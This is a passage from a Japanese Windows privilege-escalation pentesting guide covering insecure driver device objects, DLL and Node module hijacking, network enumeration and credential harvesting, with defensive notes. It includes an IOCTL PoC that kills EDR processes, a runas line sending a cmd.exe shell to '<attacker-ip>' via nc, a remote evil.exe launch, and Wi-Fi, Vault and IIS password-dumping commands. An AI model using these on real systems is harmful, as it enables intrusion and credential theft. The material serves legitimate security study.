一部の署名済みサードパーティ製ドライバーは、IoCreateDeviceSecure を使って強力な SDDL を設定したデバイスオブジェクトを作成しますが、DeviceCharacteristics で FILE_DEVICE_SECURE_OPEN を設定し忘れています。このフラグがないと、余分なコンポーネントを含むパス経由でデバイスを開いた場合にセキュア DACL が適用されません。そのため、権限のないユーザーでも、次のような名前空間パスを使ってハンドルを取得できます：<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\a何でも
- \\ .\\amsdk\\anyfile（実際の事例より）

ユーザーがデバイスを開けるようになると、ドライバーが公開する特権付き IOCTL を悪用して、LPE や改ざんを行える可能性があります。実環境で確認された機能の例：
- 任意のプロセスに対するフルアクセス権限付きハンドルを返す（トークン窃取／DuplicateTokenEx や CreateProcessAsUser による SYSTEM シェル）。
- 制限のない生ディスクの読み取り／書き込み（オフラインでの改ざん、起動時に実行される永続化の手口）。
- Protected Process/Light（PP/PPL）を含む任意のプロセスを終了させ、ユーザーモードからカーネル経由で AV/EDR を停止できる。

最小限の PoC パターン（ユーザーモード）：
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

開発者向けの緩和策
- DACL による制限を意図したデバイスオブジェクトを作成する際は、必ず FILE_DEVICE_SECURE_OPEN を設定してください。
- 特権操作では呼び出し元のコンテキストを検証してください。プロセスの終了やハンドルの返却を許可する前に、PP/PPL のチェックを追加してください。
- IOCTL を制限し（アクセスマスク、METHOD_*、入力検証）、カーネルの権限を直接使うのではなく、ブローカーを介するモデルを検討してください。

防御側の検知アイデア
- 疑わしいデバイス名（例：\\ .\\amsdk*）に対するユーザーモードからのオープンや、悪用を示す特定の IOCTL シーケンスを監視します。
- Microsoft の脆弱なドライバーのブロックリスト（HVCI/WDAC/Smart App Control）を適用し、独自の許可／拒否リストも管理します。


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>PATH を利用した DLL ハイジャック

**PATH に含まれるフォルダーへの書き込み権限**があれば、プロセスが読み込む DLL をハイジャックし、**権限を昇格**できる可能性があります。<sup>[[2]](#references)</sup>

PATH 内のすべてのフォルダーのアクセス許可を確認します：

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

このチェックを悪用する方法の詳細：


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>`C:\node_modules`を介したNode.js / Electronモジュール解決の乗っ取り

これは**Windowsの制御されていない検索パス**の亜種で、`require("foo")`のような裸のインポートを実行し、想定されるモジュールが**見つからない**場合に、**Node.js**および**Electron**アプリケーションに影響します。<sup>[[20]](#references)</sup>

Nodeはディレクトリツリーを上へたどり、各親ディレクトリの`node_modules`フォルダーを確認してパッケージを解決します。Windowsでは、この探索がドライブのルートまで到達することがあるため、`C:\Users\Administrator\project\app.js`から起動されたアプリケーションは、次の場所を検索する可能性があります。<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

**低権限のユーザー**が`C:\node_modules`を作成できる場合、悪意のある`foo.js`（またはパッケージフォルダー）を仕込み、**より高い権限で動作するNode/Electronプロセス**が、見つからない依存関係を解決するのを待つことができます。ペイロードは被害プロセスのセキュリティコンテキストで実行されるため、対象が管理者として実行されている場合、昇格されたスケジュールタスク／サービスラッパーから実行されている場合、または自動起動する特権デスクトップアプリの場合、これは**LPE**になります。

これは特に、次のような場合によく見られます。

- 依存関係が`optionalDependencies`に宣言されている<sup>[[22]](#references)</sup>
- サードパーティ製ライブラリが`require("foo")`を`try/catch`で囲み、失敗しても処理を続ける
- 本番ビルドからパッケージが削除された、パッケージング時に含められなかった、またはインストールに失敗した
- 脆弱な`require()`がメインアプリケーションのコードではなく、依存関係ツリーの奥深くに存在する

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>脆弱な対象を探す

**Procmon**を使って解決パスを確認します。<sup>[[23]](#references)</sup>

- `Process Name` = 対象の実行ファイル（`node.exe`、ElectronアプリのEXE、またはラッパープロセス）でフィルターする
- `Path`に`contains` `node_modules`を指定してフィルターする
- `NAME NOT FOUND`と、`C:\node_modules`以下で最後に成功したオープンに注目する

展開済みの`.asar`ファイルやアプリケーションのソースコードで役立つ、コードレビュー時のパターン：

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>悪用

1. Procmonまたはソースコードの確認から**見つからないパッケージ名**を特定します。
2. 存在しない場合は、ルートの検索ディレクトリを作成します。

```powershell
mkdir C:\node_modules
```

3. 想定される名前と完全に一致するモジュールを配置します。

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. 被害アプリケーションを起動します。アプリケーションが`require("foo")`を試行し、正規のモジュールが存在しない場合、Nodeは`C:\node_modules\foo.js`を読み込む可能性があります。

このパターンに当てはまる、実際に使われている任意モジュールの例としては`bluebird`や`utf-8-validate`がありますが、再利用可能なのは**手法**です。つまり、特権で動作するWindows上のNode/Electronプロセスが解決する**見つからない裸のインポート**を探します。

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>検出と強化のアイデア

- ユーザーが`C:\node_modules`を作成した場合や、そこに新しい`.js`ファイル／パッケージを書き込んだ場合にアラートを発します。
- `C:\node_modules\*`から読み取りを行う高整合性プロセスを探します。
- 本番環境ではすべてのランタイム依存関係をパッケージに含め、`optionalDependencies`の使用状況を監査します。
- サードパーティコードに、エラーを黙って無視する`try { require("...") } catch {}`パターンがないか確認します。
- ライブラリが対応している場合は、オプションのプローブを無効にします（たとえば、一部の`ws`のデプロイでは、`WS_NO_UTF_8_VALIDATE=1`を指定してレガシーな`utf-8-validate`のプローブを回避できます）。

## <span class="translation-source-anchor" id="network"></span>ネットワーク

### <span class="translation-source-anchor" id="shares"></span>共有

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>hostsファイル

hostsファイルにハードコードされた他の既知のコンピューターがないか確認します

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>ネットワークインターフェースとDNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>開いているポート

外部から**制限されたサービス**を確認します

```bash
netstat -ano #Opened ports?
```

ローカルのリスナーについては、そのPIDをプロセスの所有者、実行ファイルのパス、および起動元となるサービスやスケジュールされたタスクと照合します。リモート制御サービスでデスクトップユーザーとしてアクセスできるのは、その認証とコマンド制御で許可されている場合に限られます。より高い権限を持つアカウントで動作するカスタムTCPアプリケーションは、別途調査すべき対象です。リスナーとバイナリのパスは手掛かりにすぎません。認証後にメモリ破損を引き起こす経路については、該当するバイナリと、そこに到達可能な入力を分析する必要があります。公開ポートがシステムプロセスに属しているように見える場合は、バックエンドサービスを特定する前に[`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)と照合します。転送ルールがあるだけでは、宛先に到達可能であることや、脆弱性があることの証明にはなりません。

### <span class="translation-source-anchor" id="routing-table"></span>ルーティングテーブル

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>ARPテーブル

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>ファイアウォールルール

[**ファイアウォール関連のコマンドについては、このページを確認してください**](../basic-cmd-for-pentesters.md#firewall) **（ルールの一覧表示、作成、無効化など）**

ネットワーク列挙用の[コマンドはこちらにもあります](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Windows Subsystem for Linux（wsl）

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

バイナリ`bash.exe`は`C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`にもあります

rootユーザーを取得すると、任意のポートでリッスンできます（`nc.exe`でポートをリッスンするのが初めての場合、ファイアウォールで`nc`を許可するかどうかをGUIで確認されます）。

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

bashをrootとして簡単に起動するには、`--default-user root`を試してください

フォルダー`C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`で`WSL`のファイルシステムを確認できます

WSL内でLinuxの`root`になっても、それだけでWindowsの管理者権限が得られるわけではありません。現在のWindowsユーザーがディストリビューションのファイルシステムを読み取れる場合は、資格情報が記録されている可能性のあるコマンドが含まれるシェル履歴ファイル（`/root/.bash_history`など）を確認してください。ただし、権限昇格には引き続き、より高い権限を持つ有効なアカウントと、許可された認証手段が必要です。`LocalState\rootfs`という構成は古いWSLインストールに該当します。WSL 2では通常、ディストリビューションは[`ext4.vhdx`仮想ディスク](https://learn.microsoft.com/en-us/windows/wsl/disk-space)に保存されるため、まず実際のディストリビューションと保存先を特定してください。自動列挙時に履歴の内容を出力しないでください。

## <span class="translation-source-anchor" id="windows-credentials"></span>Windowsの資格情報

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Winlogonの資格情報

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

`DefaultUserName`と`DefaultDomainName`は資格情報ではなく、アカウントの情報として扱ってください。`DefaultPassword`または`AltDefaultPassword`の値が空でない場合、レジストリに平文のパスワードが存在することを示しています。`AutoAdminLogon=1`であっても、平文のパスワードを読み取れない場合は、手掛かりにすぎません。[Sysinternals AutologonはパスワードをLSAシークレットとして保存できます](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon)。通常のレジストリ読み取りだけでは、そのシークレットが存在するか、取得可能かどうかは確認できません。資格情報の漏えいを報告する前に、アクセス権と実際のログオン構成を確認してください。

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>資格情報マネージャー／Windows Vault

[https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>から\
Windows Vaultには、**Windows**が**ユーザーを自動的にログインさせる**ために使用できる、サーバー、Webサイト、その他のプログラムの資格情報が保存されます。最初は、Facebook、Twitter、Gmailなどのサイトの資格情報をユーザーが保存し、ブラウザーに自動ログインさせる仕組みのように聞こえるかもしれませんが、そうではありません。

Windows Vaultには、Windowsがユーザーを自動的にログインさせるための資格情報が保存されます。つまり、リソース（サーバーまたはWebサイト）へのアクセスに資格情報が必要な**Windowsアプリケーション**であれば、**この資格情報マネージャー**とWindows Vaultを利用して、ユーザーが毎回ユーザー名とパスワードを入力する代わりに、保存された資格情報を使用できます。

アプリケーションが資格情報マネージャーと連携しない限り、特定のリソースの資格情報を利用することはできないと思います。したがって、アプリケーションでVaultを利用するには、既定の保存領域からそのリソースの資格情報を取得するために、**資格情報マネージャーと通信して資格情報を要求する**必要があります。

`cmdkey`を使って、コンピューターに保存されている資格情報を一覧表示します。

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

次に、`/savecred`オプションを`runas`と併用すると、保存済みの資格情報を使用できます。次の例では、SMB共有を介してリモートのバイナリを呼び出しています。

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

指定した資格情報を`runas`で使用する

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

mimikatz、lazagne、[credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html)、[VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html)、または[Empire Powershells module](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1)から取得できます。

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP パスワード保管庫 / 資格情報ロッカー

最新のWindows UWPアプリケーション、Microsoft Edge、および最新のシステムサービスは、認証トークンや平文パスワードをUniversal Windows Platform（UWP）の`PasswordVault`（`vaultcmd`では`Web Credentials`としても公開）内に保存します。このストレージ領域はセッションごとに分離されており、管理者権限や`SeDebugPrivilege`なしでネイティブに復号できます。

ユーザーのアクティブなセッション内で次のPowerShellコマンドを実行すると、保存されているすべてのユーザー名と平文パスワードを即座にダンプして復号できます。

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

**データ保護API（DPAPI）** は、データを対称暗号化する方法を提供します。主にWindowsオペレーティングシステム内で、非対称秘密鍵の対称暗号化に使用されます。この暗号化では、ユーザーまたはシステムのシークレットを利用してエントロピーを大幅に高めます。

**DPAPIでは、ユーザーのログインシークレットから導出された対称鍵を使って鍵を暗号化できます**。システム暗号化の場合は、システムのドメイン認証シークレットを使用します。

DPAPIで暗号化されたユーザーRSA鍵は、`%APPDATA%\Microsoft\Protect\{SID}`ディレクトリに保存されます。`{SID}`はユーザーの[セキュリティ識別子](https://en.wikipedia.org/wiki/Security_Identifier)を表します。**ユーザーの秘密鍵を保護するマスターキーと同じファイル内に併置されたDPAPI鍵**は、通常、64バイトのランダムデータで構成されます。（このディレクトリへのアクセスは制限されているため、CMDの`dir`コマンドでは内容を一覧表示できませんが、PowerShellでは表示できます）。

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

適切な引数（`/pvk`または`/rpc`）を指定して、**mimikatz module**の`dpapi::masterkey`を使うと復号できます。

**マスターパスワードで保護された資格情報ファイル**は、通常、次の場所にあります。

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

適切な`/masterkey`を指定して、**mimikatz module**の`dpapi::cred`を使うと復号できます。\
（root権限があれば）`sekurlsa::dpapi`モジュールを使って、**メモリ**から多数のDPAPI**マスターキー**を**抽出**できます。


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>PowerShell資格情報

**PowerShell資格情報**は、暗号化された資格情報を手軽に保存する手段として、**スクリプト作成**や自動化タスクでよく使われます。資格情報は**DPAPI**で保護されるため、通常、作成時と同じコンピューター上の同じユーザーでしか復号できません。

エクスポートされた資格情報のファイル名やパスは任意で、`.xml`であるとは限りません。スクリプトやファイル一覧からファイルの存在が分かった場合は、`C:\Users`にあると決めつけず、アカウントの実際のプロファイルディレクトリを特定してください。[Windowsではプロファイルが別の場所に配置されることがあります](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory)。ファイルの内容を読めても、それは手がかりにすぎません。[Windowsの`Export-Clixml`は、暗号化された資格情報をエクスポート元のユーザーとコンピューターに紐付けます](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml)。また、回収したアカウントが対象サービスで有効な権限を持っているかは、別途確認する必要があります。通常の列挙では暗号化値や平文値を表示せず、まずパスとACLを確認してください。

ファイルに含まれるPS資格情報を**復号**するには、次のようにします。

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>保存済みRDP接続

`HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
および`HKCU\Software\Microsoft\Terminal Server Client\Servers\`で確認できます

### <span class="translation-source-anchor" id="recently-run-commands"></span>最近実行したコマンド

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**リモート デスクトップ資格情報マネージャー**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

適切な`/masterkey`を指定して**Mimikatz**の`dpapi::rdg`モジュールを使い、**任意の.rdgファイルを復号**します\
Mimikatzの`sekurlsa::dpapi`モジュールを使うと、メモリから**多数のDPAPIマスターキーを抽出**できます

**mRemoteNGは別の接続ストアを使用します。** `%APPDATA%\mRemoteNG`およびユーザーのドキュメントにある読み取り可能なXMLを調べてください。`config.xml`のような一般的な名前のファイルも対象です。XMLファイルを資格情報の手掛かりとして扱う前に、接続スキーマと暗号化された`Password`属性を特定してください。保存された値はDPAPI/RDCManのパスワードではありません。復元できるかどうかは、ファイルの暗号化設定とカスタムのマスターパスワードが使われたかどうかによります。広範な列挙中に暗号化された値を表示しないでください。

**Remote Desktop Plusのプロファイルエクスポート**も、ユーザーディレクトリや共有の管理フォルダーに読み取り可能な形で保存されている場合があります。従来形式の`profiles.xml`エクスポートには、`Data/Profile`エントリと、`ProfileName`、`Password`、`Secure`要素が含まれています。パスワード要素が空でない場合は、値を表示したり平文だと決めつけたりせず、資格情報の手掛かりとして扱ってください。[ベンダーの説明](https://www.donkz.nl/)によると、プロファイル保護は作成に使われたアカウントとコンピューターに紐付けることも、保護を弱めに設定することもできます。そのファイルを頼りにする前に、ファイルの出所と復元条件を確認してください。

### <span class="translation-source-anchor" id="sticky-notes"></span>付箋

Windowsワークステーションでは、付箋アプリがデータベースファイルであることに気づかず、**パスワード**などの情報をSticky Notesアプリに保存している人がよくいます。このファイルは`C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`にあります。検索して調べる価値は常にあります。

付箋アプリにパスワードなどの情報を保存する人もいます。Microsoftのパッケージ版Sticky Notesアプリでは、通常、付箋は`C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`に保存されます。古いアプリや別のアプリでは、LevelDBを含む他のユーザープロファイル内の保存場所が使われる場合があります。SQLiteファイルが見つからないからといって付箋が存在しないと判断する前に、インストールされているアプリと保存形式を特定してください。

Sticky NotesがSQLiteの先行書き込みログを使用している場合、`plum.sqlite`だけをコピーすると、直近にコミットされた付箋が含まれないことがあります。データベースの整合性のあるコピーとともに`plum.sqlite-wal`も保持し、可能であれば`plum.sqlite-shm`も含めてください。共有メモリのインデックスは再構築できますが、WALはデータベースの永続状態の一部です。[SQLiteのWALドキュメント](https://www.sqlite.org/wal.html)を参照してください。アカウント名やパスワードを含むメモは、認証情報の手がかりにすぎません。アカウント、許可されたアクセス権、パスワードの使い回しは、それぞれ個別に確認してください。暗号化されたパスワードマネージャーのレコードを、より高い権限のログイン情報と判断するには、実際の復号鍵とアプリケーション固有の解釈も必要です。

### AppCmd.exe

**AppCmd.exeからパスワードを復元するには、Administratorsグループのメンバーであり、高い整合性レベルで実行する必要があることに注意してください。**\
**AppCmd.exe**は、`%systemroot%\system32\inetsrv\`ディレクトリにあります。\
このファイルが存在する場合、一部の**認証情報**が設定されており、**復元できる**可能性があります。

このコードは[**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1)から抽出されました：

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

`C:\Windows\CCM\SCClient.exe`が存在するか確認します。\
インストーラーは**SYSTEM権限で**実行され、多くは**DLLサイドローディングに対して脆弱です（情報元：** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)）。

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>ファイルとレジストリ（認証情報）

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>サポートツールのレジストリに残る認証情報の痕跡

一部の古いリモートサポート環境では、固定のアプリケーションレジストリキーの下に、パスワード関連の値名が残されています。たとえば、[ベンダーによるレジストリキーの説明](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988)によると、TeamViewerの`SecurityPasswordAES`は、バージョン9より前では設定済みの固定セッションパスワードを示していました。値名のマーカーは調査の手がかりにすぎません。認証情報を評価する前に、インストールされているバージョン、読み取り可能な値データ、その形式、現在の認証動作を確認してください。リモートサポートのパスワードから、より高い権限を持つWindowsアカウントへの移行を確認するには、実際にパスワードが使い回されていることと、そのアカウントへのアクセスが許可されていることも必要です。通常の列挙結果には、暗号文や復元したパスワードを含めないでください。

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>シートが保護された共有スプレッドシート

共有ワークブックにアカウントデータが含まれている疑いがある場合は、読み取り可能かどうかを確認し、**ファイルの暗号化**と、ワークシートの保護や非表示列とを区別してください。[Microsoftによると](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel)、ワークシートの保護は編集を制限するもので、セキュリティ機能ではありません。それだけでは、ワークブックの内容が暗号化されているとは判断できません。許可された関連ファイルだけを確認し、広範な列挙を行う際は、候補となる秘密情報を出力しないようにしてください。`.xlsx`ファイルへのパスが読み取れること、シートが保護されていること、または列が非表示であることだけでは、認証情報の存在や、いずれかのアカウントがより高い権限を持つことの証明にはなりません。実際のデータと現在のアカウント権限を、それぞれ個別に確認してください。

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>CIサーバーに残る変更パッチ

CIサーバーは、ビルドの完了後も、送信されたソースコードの変更をデータディレクトリに保持していることがあります。[TeamCityのドキュメントでは](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html)、リモート実行の変更を保存する場所として`system/changes`が記載されています。データディレクトリは設定可能であり、必ずしも`ProgramData`の下にあるとは限りません。読みやすいパッチであれば、認証情報ファイル、暗号化キー、またはその両方を使用するスクリプトへの参照が削除または追加されたことを確認できます。たとえば、PowerShell の `ConvertTo-SecureString -Key` ワークフローでは、暗号化された文字列だけでなく AES キーも必要です。[Microsoft は、](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring)キーが別途渡されることを説明しています。まずアクセス可能なパッチ名だけを確認し、その後、権限の範囲内で関連コンテンツを調べます。通常の列挙結果に秘密情報を出力しないでください。パッチのパス、暗号化された値、またはキーへの参照だけでは、有効な認証情報や、より高い権限でのアクセスを証明できません。データディレクトリの ACL を制限し、ビルド変更に秘密情報をコミットしないでください。

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>カスタムのローカル管理者パスワードローテーション

独自に作成したパスワードローテーターは、暗号化されたローカル管理者パスワードをローカルサービスに保存し、データストアの認証情報を読み取り可能な `.env` ファイルまたはアップデーターのバイナリの隣に置いている場合があります。アップデーターのスケジュールタスク、アカウント、構成の ACL、リスナー、データストアのアクセス許可をまとめて確認してください。ループバックのみにバインドされたデータストアでも、有効な認証情報を持つローカルユーザーからはアクセスできます。ただし、認証できるだけでは関連レコードの読み取り権限があるとは限りません。暗号化シードまたはキー素材が暗号文と同じ場所からアクセス可能な場合は、暗号化を信頼する前に、実際の鍵導出方法を確認してください。公開されたシードから Go の [`math/rand`](https://pkg.go.dev/math/rand) を使って AES キーを決定論的に導出する方式は、そのパスワードの保護には適していません。Go のドキュメントでも、このパッケージはセキュリティ上重要な乱数生成には不適切とされています。復元したパスワードをエスカレーション経路として扱う前に、それが現在も有効であり、ローカルの Administrators グループに属するアカウントのものであることを確認してください。スケジュールタスク、`.env` のパス、または暗号化されたデータだけでは、これらの条件はいずれも証明できません。通常の列挙結果にパスワードやキー素材を出力しないでください。

管理対象のローカル管理者パスワードには [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) を使用してください。Windows LAPS のディレクトリまたは Entra を基盤とするストレージとアクセス制御は、カスタムのローカルデータストアのものとは異なります。同様に、認証済みのデータストアユーザーが特定のインデックスを読み取れるかどうかは、[Elasticsearch のロール](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/)によって決まります。

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Java サーバープラグインのアーカイブと認証情報の使い回し

